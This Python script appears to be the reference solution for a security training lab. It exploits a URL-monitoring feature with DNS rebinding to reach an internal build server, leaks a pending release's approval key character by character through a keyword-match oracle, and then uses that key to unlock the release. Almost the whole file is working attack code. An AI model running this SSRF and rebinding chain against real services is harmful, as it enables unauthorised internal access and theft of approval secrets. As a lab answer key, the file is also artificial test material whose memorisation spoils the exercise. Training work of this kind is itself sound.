#!/usr/bin/env python3
"""REST-INS-02 · Rebind, ask, approve: the reference solution (standard library only).

    python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password ...

1. Sign in and create an API key. The monitor list's script calls POST /api/v2/monitors/check?verbose=1, which adds
   keyword_found to the answer.
2. Check the build server directly: "That address can't be monitored."
3. Check a rebinding name (first answer the exploit server, then the build server) with the keyword "releases":
   the address check resolves the name once, the request resolves it again, and keyword_found is true.
4. Read the pending release's approval key one character at a time: keyword_found says whether
   "approval_key":"<prefix><c> is on the page (a fresh name for every check).
5. Send the release id and the approval key to POST /api/v2/integrations/ci/approvals: the release is unlocked and
   the answer carries the unlock code.
6. Wait until the dashboard shows the lab solved. Exit 0 when solved, 1 when the attempt was refused.
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import os
import re
import secrets
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LAB = "rest-ins-02-monitor-release"
ALPHABET = "abcdefghijklmnopqrstuvwxyz234567"
KEY_LENGTH = 8
CORP = os.environ.get("CORP_NET", "172.31.93")
INET = os.environ.get("INET_NET", "203.0.113")
CI = f"{CORP}.30"
EXPLOIT = f"{INET}.10"
CSRF = re.compile(r'<meta\s+name="csrf-token"\s+content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"')


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Client:
    def __init__(self, base: str, cookies: bool = True):
        self.base = base.rstrip("/")
        handlers = [urllib.request.ProxyHandler({}), NoRedirect()]
        if cookies:
            handlers.append(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.opener = urllib.request.build_opener(*handlers)

    def request(self, method: str, path: str, data: bytes | None = None, headers: dict | None = None):
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=headers or {})
        try:
            with self.opener.open(req, timeout=60) as resp:
                return resp.status, dict(resp.headers.items()), resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, dict(exc.headers.items()), exc.read().decode("utf-8", "replace")

    def csrf(self, path: str) -> str:
        _status, _headers, text = self.request("GET", path)
        m = CSRF.search(text)
        if not m:
            raise SystemExit(f"no CSRF token on {path}")
        return html.unescape(m.group(1) or m.group(2))

    def form(self, path: str, fields: dict, csrf_from: str = "/"):
        fields = dict(fields, csrf_token=self.csrf(csrf_from))
        return self.request("POST", path, urllib.parse.urlencode(fields).encode(),
                            {"Content-Type": "application/x-www-form-urlencoded"})

    def api(self, method: str, path: str, key: str, payload: dict | None = None):
        data = json.dumps(payload).encode() if payload is not None else None
        headers = {"Authorization": f"Bearer {key}", "Accept": "application/json"}
        if data is not None:
            headers["Content-Type"] = "application/json"
        status, _h, text = self.request(method, path, data, headers)
        try:
            return status, json.loads(text or "null") or {}
        except ValueError:
            return status, {"raw": text[:200]}


def sign_in(app: Client, user: str, password: str) -> None:
    status, _h, _t = app.form("/login", {"username": user, "password": password}, csrf_from="/login")
    if status not in (302, 303):
        raise SystemExit(f"sign-in failed: HTTP {status}")


def api_key(app: Client) -> str:
    for _attempt in range(2):
        status, headers, text = app.form("/settings/api-keys", {"name": "release check"}, csrf_from="/settings/api-keys")
        if status in (302, 303):
            _s, _h, text = app.request("GET", urllib.parse.urlsplit(headers.get("Location", "/settings/api-keys")).path)
        m = re.search(r'id="new-key">([^<]+)<', text)
        if m:
            return html.unescape(m.group(1)).strip()
        _s, _h, page = app.request("GET", "/settings/api-keys")
        for key_id in re.findall(r'action="/settings/api-keys/(\d+)/revoke"', page):   # at the 10-key limit
            app.form(f"/settings/api-keys/{key_id}/revoke", {}, csrf_from="/settings/api-keys")
    raise SystemExit("no API key was shown")


class Checker:
    """Keyword checks through the verbose quick check, each on a fresh rebinding name."""

    def __init__(self, app: Client, key: str):
        self.app, self.key = app, key
        self.run, self.count = secrets.token_hex(3), 0

    def url(self) -> str:
        self.count += 1
        name = f"q{self.count}x{self.run}.{EXPLOIT.replace('.', '-')}.{CI.replace('.', '-')}.rebind.oast.test"
        return f"http://{name}:8080/api/releases/pending"

    def found(self, keyword: str) -> bool | None:
        status, data = self.app.api("POST", "/api/v2/monitors/check?verbose=1", self.key,
                                    {"url": self.url(), "keyword": keyword})
        if status != 200:
            return None
        return bool(data.get("keyword_found"))


def solved(academy: Client, wait: float) -> bool:
    deadline = time.time() + wait
    while True:
        status, _h, text = academy.request("GET", f"/labs/{LAB}/status")
        if status == 200 and json.loads(text).get("solved"):
            return True
        if time.time() > deadline:
            return False
        time.sleep(0.5)


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--app", default="http://127.0.0.1:9080")
    ap.add_argument("--academy", default="http://127.0.0.1:9090")
    ap.add_argument("--user", default="maya.chen")
    ap.add_argument("--password", required=True)
    args = ap.parse_args()

    app, academy = Client(args.app), Client(args.academy)
    sign_in(app, args.user, args.password)
    key = api_key(app)
    _s, _h, page = app.request("GET", "/monitors")
    scripts = re.findall(r'<script[^>]+src="([^"]+monitors[^"]*\.js)', page)
    script = app.request("GET", urllib.parse.urlsplit(scripts[0]).path)[2] if scripts else ""
    print(f"1. signed in and created an API key; the monitor script uses ?verbose=1: {'verbose=1' in script}")

    status, data = app.api("POST", "/api/v2/monitors/check?verbose=1", key,
                           {"url": f"http://{CI}:8080/api/releases/pending", "keyword": "releases"})
    print(f"2. the build server directly: HTTP {status} {data.get('error') or data}")

    checker = Checker(app, key)
    if not checker.found('"releases"'):
        print("3. blocked: the rebinding name was not checked against the build server")
        return 1
    print("3. a rebinding name reached the build server's pending releases")

    value = ""
    while len(value) < KEY_LENGTH:
        for c in ALPHABET:
            hit = checker.found(f'"approval_key":"{value}{c}')
            if hit is None:
                print(f"blocked: a check was refused after {value!r}")
                return 1
            if hit:
                value += c
                break
        else:
            print(f"no character matched after {value!r}")
            return 1
    print(f"4. the approval key is {value} ({checker.count} checks)")

    _s, _h, panel = app.request("GET", "/admin/integrations/ci")
    m = re.search(r"\((rel-[0-9-]+)\)", panel)
    release = m.group(1) if m else "rel-2026-12-24-1"
    status, data = app.api("POST", "/api/v2/integrations/ci/approvals", key, {"release": release, "key": value})
    print(f"5. approve {release}: HTTP {status} {json.dumps(data)[:200]}")
    if status != 200 or not data.get("unlocked"):
        return 1
    if solved(academy, 20):
        print("6. solved")
        return 0
    print("the release was unlocked, but the dashboard did not show the lab solved")
    return 1


if __name__ == "__main__":
    sys.exit(main())
